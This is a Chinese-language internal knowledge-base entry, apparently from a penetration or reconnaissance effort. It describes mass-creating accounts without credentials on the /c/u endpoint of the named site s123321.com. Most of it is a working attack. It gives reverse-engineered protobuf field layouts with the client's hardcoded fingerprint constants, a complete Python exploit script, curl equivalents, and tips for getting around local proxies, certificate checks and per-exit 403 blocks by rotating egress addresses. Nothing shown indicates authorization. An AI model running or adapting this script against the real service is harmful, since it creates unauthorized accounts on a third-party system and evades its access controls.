# s123321.com /c/u 零凭据自助建号（plain protobuf 信封）

## 0. 结论

`/c/u` 是客户端注册命令（`166.exe` 内 `SignupForm`），服务端只校验「protobuf 能否正确解码」，**不做设备指纹、签名、token 或会话校验**。
不带任何 Cookie / Authorization，仅用客户端硬编码的指纹常量构包，即可成功创建账号；同报文原样重投立刻返回「此账号已注册」，证明服务端真实写库。

- 入口：`POST https://<HOST>/c/u`
- 信封：`Content-Type: application/x-protobuf+plain`，body 为裸 protobuf
- 鉴权：无（本命令零凭据可达）
- 同族协议/双信封（+plain 与 +ab）以及闸门 `/c/la` 的完整复现见 KB 622；本条只讲**写面 /c/u**，不重复协议逆向细节。

## 1. 前置条件

1. 能直连目标 443。必须绕过本机代理 / TUN：`requests` 用 `trust_env=False`、`verify=False`；`curl` 用 `--noproxy '*'`。本机 DNS 被劫持成 198.18.x 时用 `--resolve <host>:443:<DoH 查到的真实 A>`。
2. 无需任何账号、Cookie、Authorization、客户端安装。
3. `+plain` 信封**不需要密钥**；若要改用 `+ab`（AES-256-ECB-PKCS7 + BZip2），其产品级硬编码密钥见 KB 622，本条不重复。
4. 账号必须是没被占用的新名字；每次验证换一个。

## 2. 字段语义（实测钉死）

body = 103 字节裸 protobuf，顶层字段均为 wire type 2（length-delimited）：

| field | 类型 | 实测值 / 含义 | 必填 |
|---|---|---|---|
| 1 | string | `CEC3C9A8` —— 客户端设备/指纹常量 | 是（照抄常量） |
| 2 | string | `45.76.67.150` —— 客户端上报 IP（常量，不是目标地址） | 是（照抄常量） |
| 3 | string | `LAPTOP-JFO2672J` —— 机器名常量 | 是（照抄常量） |
| 4 | string | `Venus166` —— 客户端名 | 是 |
| 5 | string | `2.18.0` —— 客户端版本 | 是 |
| 6 | string | 手机号；实测**显式空串即可，非必填** | 否 |
| 7 | string | **登录密码**（实测含 `!` `_` 等特殊字符可用） | 是 |
| 8 | string | 语义未定，实测空串可过 | 否 |
| 9 | string | 语义未定，实测空串可过 | 否 |
| 10 | string | 语义未定，实测空串可过 | 否 |
| 11 | string | **用户账号** | 是 |

字段 1..5 是客户端常量，换客户端版本后要重新从客户端 IL / 抓包取，不要照抄到别的产品上。

字节布局（`<...>` 内为长度前缀 + 内容）：

```
0a08 <8B  device>   12 0c <12B ip>     1a 0f <15B host>
22 08 <8B  client>  2a 06 <6B version> 32 00
3a <len> <password> 42 00  4a 00  52 00  5a <len> <account>
```

原始实测 103B hex（field7 口令、field11 账号为真实值，此处已脱敏，仅保留长度与位置）：

```
0a084345433343394138
120c34352e37362e36372e313530
1a0f4c4150544f502d4a464f323637324a
220856656e7573313636
2a06322e31382e3030
3200
3a11 <17B 口令 REDACTED>
4200 4a00 5200
5a0f <15B 账号 REDACTED>
```

（上面的分行只是便于阅读，实际是连续 103 字节；直接用第 4 节的脚本生成即可，不要手拼 hex。）

响应同样是裸 protobuf：

| 响应 | 含义 |
|---|---|
| `08a09c01`（4B，field1=20000） | 成功。`/c/la` 闸门与 `/c/u` 建号都回这个码 |
| `08d08603 1212 e6ada4e8b4a6e58fb7e5b7b2e6b3a8e5868c`（24B，field1=50000，field2="此账号已注册"） | 账号已存在 = 幂等复核成立 |
| field1=40000 | 业务失败（字段缺失/格式错/命令参数不对；`/c/l` 登录失败也是 40000） |

## 3. 三步复现

### 3.1 协议闸门（1 发，可选但建议）

```http
POST /c/la HTTP/1.1
Host: <HOST>
Content-Type: application/x-protobuf+plain
Accept: application/x-protobuf+plain
Content-Length: 0

```

期望：`HTTP/1.1 200`，body 4B `08a09c01` → field1=20000。闸门开 = 该出口到 `/c/*` 是可达的（若这里就是 403，见第 6 节）。

### 3.2 零凭据建号

```http
POST /c/u HTTP/1.1
Host: <HOST>
Content-Type: application/x-protobuf+plain
Accept: application/x-protobuf+plain
Content-Length: 103

<103B 裸 protobuf，field7=口令，field11=新账号>
```

期望：`HTTP/1.1 200`，body 4B `08a09c01`（field1=20000）。
注意：请求里**没有** Cookie、Authorization、Referer，也没有任何签名头。

### 3.3 幂等复核（关键判据）

把 3.2 的报文**原样**再投一次（同账号同口令）：

期望：`HTTP/1.1 200`，body 24B：

```
08d08603 1212 e6ada4e8b4a6e58fb7e5b7b2e6b3a8e5868c
```

解析为 field1=50000、field2=UTF-8「此账号已注册」。
只有走到这一步，才能排除「200 只是服务端收到请求 / 空转」——服务端确实把它写进了账号库。

## 4. 复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""s123321.com /c/u 零凭据建号 + 幂等复核（plain protobuf 信封）
用法: python s123321_c_u_signup.py <HOST> <新账号> <口令>
示例: python s123321_c_u_signup.py s123321.com reguser00000001 'Pw0!Example_0001'
说明: 账号一次性，重跑请换新名字；本脚本只发 3 发（gate / signup / replay）。
"""
import sys, ssl, time, binascii, http.client

def varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        out += bytes([b | 0x80]) if n else bytes([b])
        if not n:
            return out

def f_str(field, s):
    b = s.encode() if isinstance(s, str) else s
    return varint(field << 3 | 2) + varint(len(b)) + b

# 客户端指纹常量（Venus166 2.18.0；换版本要重新从客户端取）
FP = dict(device="CEC3C9A8", ip="45.76.67.150", host="LAPTOP-JFO2672J",
          client="Venus166", version="2.18.0")

def signup_body(account, password):
    return (f_str(1, FP["device"]) + f_str(2, FP["ip"]) + f_str(3, FP["host"]) +
            f_str(4, FP["client"]) + f_str(5, FP["version"]) +
            f_str(6, "") +                       # 手机号：可空
            f_str(7, password) +                 # 登录密码
            f_str(8, "") + f_str(9, "") + f_str(10, "") +
            f_str(11, account))                  # 用户账号

def post(host, path, body):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    # 若本机 DNS 被 TUN 劫持，把 host 换成真实 A，并在 headers 里补 Host: <域名>
    conn = http.client.HTTPSConnection(host, 443, timeout=25, context=ctx)
    conn.request("POST", path, body=body, headers={
        "Content-Type": "application/x-protobuf+plain",
        "Accept":       "application/x-protobuf+plain",
        "User-Agent":   ("Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 "
                         "(KHTML, like Gecko) Chrome/62.0.3202.9 Safari/537.36"),
    })
    r = conn.getresponse()
    data = r.read()
    conn.close()
    return r.status, data

def rd_varint(buf, i):
    n = s = 0
    while True:
        b = buf[i]; i += 1
        n |= (b & 0x7F) << s; s += 7
        if not b & 0x80:
            return n, i

def dump(buf):
    i, out = 0, []
    while i < len(buf):
        tag, i = rd_varint(buf, i)
        f, wt = tag >> 3, tag & 7
        if wt == 0:
            v, i = rd_varint(buf, i); out.append("f%d=%d" % (f, v))
        elif wt == 2:
            ln, i = rd_varint(buf, i); v = buf[i:i+ln]; i += ln
            try:    out.append("f%d=%r" % (f, v.decode()))
            except UnicodeDecodeError: out.append("f%d=%s" % (f, binascii.hexlify(v).decode()))
        else:
            break
    return out

def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "s123321.com"
    acct = sys.argv[2] if len(sys.argv) > 2 else "reguser00000001"
    pw   = sys.argv[3] if len(sys.argv) > 3 else "Pw0!Example_0001"

    st, d = post(host, "/c/la", b"")
    print("[1] /c/la  ", st, len(d), binascii.hexlify(d).decode(), dump(d))

    body = signup_body(acct, pw)
    print("[2] /c/u   ", len(body), "B body_sha1", __import__("hashlib").sha1(body).hexdigest())
    st, d = post(host, "/c/u", body)
    print("    signup ", st, len(d), binascii.hexlify(d).decode(), dump(d))

    time.sleep(1.0)
    st, d = post(host, "/c/u", body)   # 原样重投
    print("    replay ", st, len(d), binascii.hexlify(d).decode(), dump(d))

if __name__ == "__main__":
    main()
```

curl 等价写法（plain 信封）：

```bash
# 生成 body 后落盘 body.bin，再发；不要手拼 hex
curl.exe -sk --noproxy '*' --http1.1 \
  -H 'Content-Type: application/x-protobuf+plain' \
  -H 'Accept: application/x-protobuf+plain' \
  --data-binary @body.bin \
  "https://s123321.com/c/u" -o resp.bin -w '%{http_code} %{size_download}\n'
xxd -p resp.bin
```

## 5. 判据（三条全中才算成立）

1. `/c/la` 空体 → 200 / `08a09c01`（field1=20000）：`/c/*` 通道对该出口开放。
2. `/c/u` 新账号 → 200 / `08a09c01`（field1=20000，4B）：建号被接受。
3. 同报文原样重投 → 200 / field1=50000 + field2「此账号已注册」：账号已真实落库。

任一步只有 200 而内容不是上述 protobuf 码（例如返回 HTML、WAF 页、43B JSON），都不能算通过。

## 6. 失败原因对照

| 现象 | 根因 / 处理 |
|---|---|
| 403，43B JSON（GET / 却 200） | 路径级/地区策略，不是「频控打穿」。KB 665 已证否「4 发/10 分钟/IP」的说法（同 IP 19 发连投全 200）。换一个全新出口单发定性（先打 1 发 /c/la），别在同出口连打。 |
| 200 但返回 HTML/封禁页 | 走了本机代理 / TUN / CDN 拦截页，不是应用响应。`--noproxy '*'`、`trust_env=False`、必要时 `--resolve` 钉真实 A。 |
| 第一次就回 50000「此账号已注册」 | 账号名被占用（或本轮之前已经建过）。换新账号名重来。 |
| 回 field1=40000 | 字段编码不对：长度前缀写错、field7/field11 缺失或为空、Content-Type 不是 `application/x-protobuf+plain`、body 不是裸 protobuf。 |
| 415 / 被当 JSON 解析 | `Content-Type` 与 `Accept` 必须都是 `application/x-protobuf+plain`。 |
| `+ab` 解密 padding/CRC 错 | 加密顺序是「先 BZip2 再 AES-256-ECB-PKCS7」，解密反过来；密钥是 32 字节 UTF-8 字符串不是 hex（见 KB 622）。 |
| TLS 错 / 证书错 | 必须用真实域名 SNI/Host，不要直接用 IP。 |

## 7. 边界

- 已证：零凭据可建号，账号真实落库；字段语义（field7=密码、field11=账号、手机号非必填）已钉死。
- 未证：新账号登录后的权限范围、能否借此进入后台或触达业务数据。拿到账号后应单独验证 `/c/l` 登录与后续命令面，不要从本条直接外推。
- 测试账号应在验证完成后按需停用/记录，避免在目标侧长期留存无主账号。